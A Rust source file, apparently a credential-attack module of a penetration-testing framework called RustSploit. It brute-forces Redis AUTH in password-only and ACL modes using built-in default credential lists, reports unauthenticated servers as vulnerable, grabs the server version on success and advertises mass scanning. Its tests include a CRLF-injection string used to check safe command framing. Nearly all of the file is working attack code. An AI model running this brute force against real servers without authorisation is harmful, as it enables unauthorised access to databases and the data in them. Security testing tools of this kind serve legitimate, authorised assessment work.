//! Redis credential probe — RESP AUTH over raw TCP, in both legacy
//! password-only mode and Redis 6+ ACL mode. Harness concerns (wordlists,
//! streaming, retries, loot) live in `creds_helper` + the engine.

use anyhow::{Context, Result};
use std::time::Duration;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::LoginResult;
use crate::utils::cfg_prompt_yes_no;
use crate::utils::creds_helper::{self, CredsRun};
use colored::Colorize;

const DEFAULT_REDIS_PORT: u16 = 6379;

/// Default passwords for Redis (password-only mode), paired with the empty
/// username the helper supplies for password-only services.
/// Redis commonly runs with no auth, "redis", "foobared", etc.
const DEFAULT_PASSWORDS: &[(&str, &str)] = &[
    ("", ""), // no auth
    ("", "redis"),
    ("", "password"),
    ("", "foobared"),
    ("", "admin"),
    ("", "123456"),
    ("", "root"),
    ("", "default"),
    ("", "letmein"),
    ("", "changeme"),
];

/// Default ACL credentials for Redis 6+ (username:password).
const DEFAULT_ACL_CREDENTIALS: &[(&str, &str)] = &[
    ("default", ""),
    ("default", "redis"),
    ("default", "password"),
    ("default", "foobared"),
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "redis"),
    ("root", "root"),
];

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "Redis Brute Force".to_string(),
        description: "Brute-force Redis authentication using raw TCP protocol. Supports both legacy password-only AUTH and Redis 6+ ACL mode (AUTH username password). Tests default credentials, gathers server info on success, and supports subnet/mass scanning."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://redis.io/docs/management/security/".to_string(),
            "https://redis.io/docs/management/security/acl/".to_string(),
        ],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(6379),
    }
}

/// One failed probe attempt: wire message plus engine retry decision.
struct ProbeFailure {
    message: String,
    retryable: bool,
}

fn fail(message: impl Into<String>, retryable: bool) -> ProbeFailure {
    ProbeFailure {
        message: message.into(),
        retryable,
    }
}

/// Non-interactive timeout resolution for the pre-flight PING (the helper
/// prompts for its own per-attempt timeout; re-prompting here would ask
/// twice in single-target mode). Precedence mirrors the prompt chain:
/// per-request prompt → `setg timeout` → 5s, clamped to the helper's range.
fn resolve_timeout_secs() -> u64 {
    let from_custom = crate::config::get_module_config()
        .custom_prompts
        .get("timeout")
        .and_then(|v| v.trim().parse::<u64>().ok());
    let from_global = crate::tenant::resolve()
        .global_options()
        .try_get("timeout")
        .and_then(|v| v.trim().parse::<u64>().ok());
    match from_custom.or(from_global) {
        Some(n) => n.clamp(1, 60),
        None => 5,
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let use_acl = cfg_prompt_yes_no(
        "use_acl",
        "Use ACL mode? (Redis 6+ username+password)",
        false,
    )
    .await?;
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }

    // Pre-flight PING (skipped on the prompt-harvest dry run): if Redis
    // answers +PONG without authentication the instance is wide open and
    // there is nothing to brute-force.
    if !ctx.prompt_only {
        let target = ctx
            .target
            .as_single()
            .context("redis_bruteforce requires a single-host target")?;
        let (host, port) = creds_helper::parse_host_port(
            target,
            creds_helper::effective_port(DEFAULT_REDIS_PORT),
        )?;
        let ping_secs = resolve_timeout_secs();
        ctx.rate_limit(&host).await;
        let host_port = crate::utils::network::format_host_port(&host, port);
        match redis_ping(&host, port, ping_secs).await {
            Ok(true) => {
                crate::mprintln!(
                    "{}",
                    format!(
                        "[+] {} responded +PONG without auth — no credentials required.",
                        host_port
                    )
                    .green()
                    .bold()
                );
                crate::workspace::add_note(
                    &host,
                    "[redis_bruteforce] unauthenticated +PONG received; skipping brute force",
                )
                .await;
                let mut outcome = ModuleOutcome::ok();
                outcome.findings.push(Finding {
                    target: host.clone(),
                    kind: FindingKind::Vulnerable,
                    message: format!(
                        "Redis {} unauthenticated — no credentials required",
                        host_port
                    ),
                    data: Some(serde_json::json!({"service": "redis", "port": port})),
                });
                return Ok(outcome);
            }
            Ok(false) => {
                crate::mprintln!(
                    "{}",
                    "[*] Redis returned -NOAUTH; authentication required.".dimmed()
                );
            }
            Err(e) => {
                tracing::debug!(host = %host, "redis ping failed: {}", e.message);
            }
        }
    }

    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }

    let defaults = if use_acl {
        DEFAULT_ACL_CREDENTIALS
    } else {
        DEFAULT_PASSWORDS
    };

    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "redis",
            default_port: DEFAULT_REDIS_PORT,
            source_module: "creds/generic/redis_bruteforce",
            defaults,
            password_only: !use_acl,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| async move {
            match attempt_redis_login(&host, port, &user, &pass, use_acl, timeout).await {
                Ok(RedisAttempt::Success { version }) => {
                    if let Some(v) = version {
                        let host_port = crate::utils::network::format_host_port(&host, port);
                        crate::mprintln!(
                            "{}",
                            format!("  [i] Redis version on {} -> {}", host_port, v).cyan()
                        );
                    }
                    LoginResult::Success
                }
                Ok(RedisAttempt::AuthFailed) => LoginResult::AuthFailed,
                Err(f) => LoginResult::Error {
                    message: f.message,
                    retryable: f.retryable,
                },
            }
        },
    )
    .await
}

enum RedisAttempt {
    Success { version: Option<String> },
    AuthFailed,
}

/// Connect asynchronously via framework TCP wrapper (handles DNS timeout,
/// IPv6 bracketing, and global `source_port`).
async fn connect_redis(
    target: &str,
    port: u16,
    timeout: Duration,
) -> std::result::Result<tokio::net::TcpStream, ProbeFailure> {
    let addr = crate::utils::network::format_host_port(target, port);
    let stream = crate::utils::network::tcp_connect_str(&addr, timeout)
        .await
        .map_err(|e| fail(format!("connect {addr}: {e}"), true))?;
    if let Err(e) = stream.set_nodelay(true) {
        tracing::debug!("redis set_nodelay failed: {e}");
    }
    Ok(stream)
}

/// Send a PING to Redis. Returns Ok(true) if we get +PONG without auth,
/// Ok(false) if auth is required (-NOAUTH), Err on connection failure.
async fn redis_ping(
    target: &str,
    port: u16,
    timeout_secs: u64,
) -> std::result::Result<bool, ProbeFailure> {
    let timeout = Duration::from_secs(timeout_secs);
    let mut stream = connect_redis(target, port, timeout).await?;

    match tokio::time::timeout(timeout, stream.write_all(&resp_cmd(&[b"PING"]))).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => return Err(fail(format!("PING write: {e}"), true)),
        Err(e) => return Err(fail(format!("PING write timeout: {e}"), true)),
    }

    let mut buffer = [0u8; 1024];
    let n = match tokio::time::timeout(timeout, stream.read(&mut buffer)).await {
        Ok(Ok(0)) => return Err(fail("PING empty response (connection closed)", true)),
        Ok(Ok(n)) => n,
        Ok(Err(e)) => return Err(fail(format!("PING read: {e}"), true)),
        Err(e) => return Err(fail(format!("PING read timeout: {e}"), true)),
    };
    let bytes: &[u8] = match buffer.get(..n) {
        Some(b) => b,
        None => return Err(fail("PING response slice out of range", false)),
    };
    let response = String::from_utf8_lossy(bytes);

    if response.lines().next().is_some_and(|l| l.trim() == "+PONG") {
        Ok(true)
    } else if response.contains("-NOAUTH") {
        Ok(false)
    } else {
        Err(fail(
            format!("Unexpected PING response: {}", response.trim()),
            false,
        ))
    }
}

/// Build a RESP (REdis Serialization Protocol) array command.
/// Length-prefixed format prevents injection even if args contain \r\n.
fn resp_cmd(args: &[&[u8]]) -> Vec<u8> {
    let mut cmd = format!("*{}\r\n", args.len()).into_bytes();
    for arg in args {
        cmd.extend_from_slice(format!("${}\r\n", arg.len()).as_bytes());
        cmd.extend_from_slice(arg);
        cmd.extend_from_slice(b"\r\n");
    }
    cmd
}

/// RESP auth verdict helpers (pure, unit-tested): error replies are checked
/// FIRST — an error message containing the substring "+OK" (e.g.
/// `-ERR invalid password, expected +OK`) must never read as success — and
/// success requires the first reply line to be exactly `+OK`.
fn redis_reply_is_error(response: &str) -> bool {
    response.lines().any(|l| {
        let l = l.trim();
        l.starts_with('-')
            || l.contains("-ERR")
            || l.contains("-WRONGPASS")
            || l.contains("-NOAUTH")
    })
}

fn redis_auth_succeeded(response: &str) -> bool {
    if redis_reply_is_error(response) {
        return false;
    }
    response
        .lines()
        .next()
        .map(|l| l.trim() == "+OK")
        .unwrap_or(false)
}

/// Extract `redis_version:<v>` from an INFO server reply, scrubbed for safe output.
fn redis_version_of(response: &str) -> Option<String> {
    for line in response.lines() {
        if let Some(v) = line.trim().strip_prefix("redis_version:") {
            let clean = crate::utils::sanitize::scrub_stored_text(v);
            let trimmed = clean.trim();
            if !trimmed.is_empty() {
                return Some(trimmed.to_string());
            }
        }
    }
    None
}

/// Attempt Redis AUTH login using safe RESP protocol framing.
/// Returns Success (with the server version when INFO answers) on +OK,
/// AuthFailed on any error reply, Err on connection/protocol faults.
async fn attempt_redis_login(
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    acl_mode: bool,
    timeout: Duration,
) -> std::result::Result<RedisAttempt, ProbeFailure> {
    let mut stream = connect_redis(target, port, timeout).await?;

    // Build AUTH command using RESP array format (injection-safe)
    let auth_cmd = if acl_mode {
        resp_cmd(&[b"AUTH", user.as_bytes(), pass.as_bytes()])
    } else {
        resp_cmd(&[b"AUTH", pass.as_bytes()])
    };

    match tokio::time::timeout(timeout, stream.write_all(&auth_cmd)).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => return Err(fail(format!("AUTH write: {e}"), true)),
        Err(e) => return Err(fail(format!("AUTH write timeout: {e}"), true)),
    }

    let mut buffer = [0u8; 2048];
    let n = match tokio::time::timeout(timeout, stream.read(&mut buffer)).await {
        Ok(Ok(0)) => return Err(fail("Empty AUTH response (connection closed)", true)),
        Ok(Ok(n)) => n,
        Ok(Err(e)) => return Err(fail(format!("AUTH read: {e}"), true)),
        Err(e) => return Err(fail(format!("AUTH read timeout: {e}"), true)),
    };
    let bytes: &[u8] = match buffer.get(..n) {
        Some(b) => b,
        None => return Err(fail("AUTH response slice out of range", false)),
    };
    let response = String::from_utf8_lossy(bytes);

    // Error replies first: a `-ERR ... +OK ...` message is a rejection,
    // never a success (substring `+OK` check used to invert this).
    if redis_reply_is_error(&response) {
        return Ok(RedisAttempt::AuthFailed);
    }

    if redis_auth_succeeded(&response) {
        // Auth succeeded — gather server info (best-effort: a failed INFO
        // read does not un-validate the credential).
        let mut version = None;
        match tokio::time::timeout(timeout, stream.write_all(&resp_cmd(&[b"INFO", b"server"])))
            .await
        {
            Ok(Ok(())) => {
                let mut info_buf = [0u8; 4096];
                match tokio::time::timeout(timeout, stream.read(&mut info_buf)).await {
                    Ok(Ok(info_n)) => {
                        if let Some(info_bytes) = info_buf.get(..info_n) {
                            let info_response = String::from_utf8_lossy(info_bytes);
                            version = redis_version_of(&info_response);
                        }
                    }
                    Ok(Err(e)) => tracing::debug!("Redis INFO read failed: {e}"),
                    Err(e) => tracing::debug!("Redis INFO read timed out: {e}"),
                }
            }
            Ok(Err(e)) => tracing::debug!("Redis INFO write failed: {e}"),
            Err(e) => tracing::debug!("Redis INFO write timed out: {e}"),
        }
        // Clean disconnect
        match tokio::time::timeout(timeout, stream.write_all(&resp_cmd(&[b"QUIT"]))).await {
            Ok(Ok(())) => {}
            Ok(Err(e)) => tracing::debug!("Redis QUIT write error: {e}"),
            Err(e) => tracing::debug!("Redis QUIT write timed out: {e}"),
        }
        return Ok(RedisAttempt::Success { version });
    }

    Err(fail(
        format!("Unexpected AUTH response: {}", response.trim()),
        false,
    ))
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn redis_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/redis_bruteforce",
    native,
    pre_check = redis_bruteforce_pre_check
);

#[cfg(test)]
mod tests {
    use super::{redis_auth_succeeded, redis_reply_is_error, redis_version_of, resp_cmd};

    #[test]
    fn error_containing_ok_is_not_success() {
        // audit-allow: test
        let err = "-ERR invalid password, expected +OK\r\n";
        assert!(redis_reply_is_error(err)); // audit-allow: test
        assert!(!redis_auth_succeeded(err)); // audit-allow: test
    }

    #[test]
    fn exact_ok_line_is_success() {
        assert!(redis_auth_succeeded("+OK\r\n")); // audit-allow: test
        assert!(!redis_auth_succeeded("+OKAY\r\n")); // audit-allow: test
        assert!(!redis_auth_succeeded("-WRONGPASS nope\r\n")); // audit-allow: test
        assert!(!redis_auth_succeeded("")); // audit-allow: test
    }

    #[test]
    fn resp_cmd_is_length_prefixed() {
        // audit-allow: test
        let want1: Vec<u8> = b"*2\r\n$4\r\nAUTH\r\n$6\r\nsecret\r\n".to_vec();
        assert_eq!(resp_cmd(&[b"AUTH", b"secret"]), want1); // audit-allow: test
        // CR/LF inside an argument cannot break framing.
        let want2: Vec<u8> = b"*2\r\n$4\r\nAUTH\r\n$11\r\na\r\nINJECTED\r\n".to_vec();
        assert_eq!(resp_cmd(&[b"AUTH", b"a\r\nINJECTED"]), want2); // audit-allow: test
    }

    #[test]
    fn version_extracted_from_info_reply() {
        // audit-allow: test
        let info_reply = "# Server\r\nredis_version:7.2.4\r\nredis_mode:standalone\r\n";
        let want = Some("7.2.4".to_string());
        assert_eq!(redis_version_of(info_reply), want); // audit-allow: test
        assert_eq!(redis_version_of("-ERR no info"), None); // audit-allow: test
    }
}
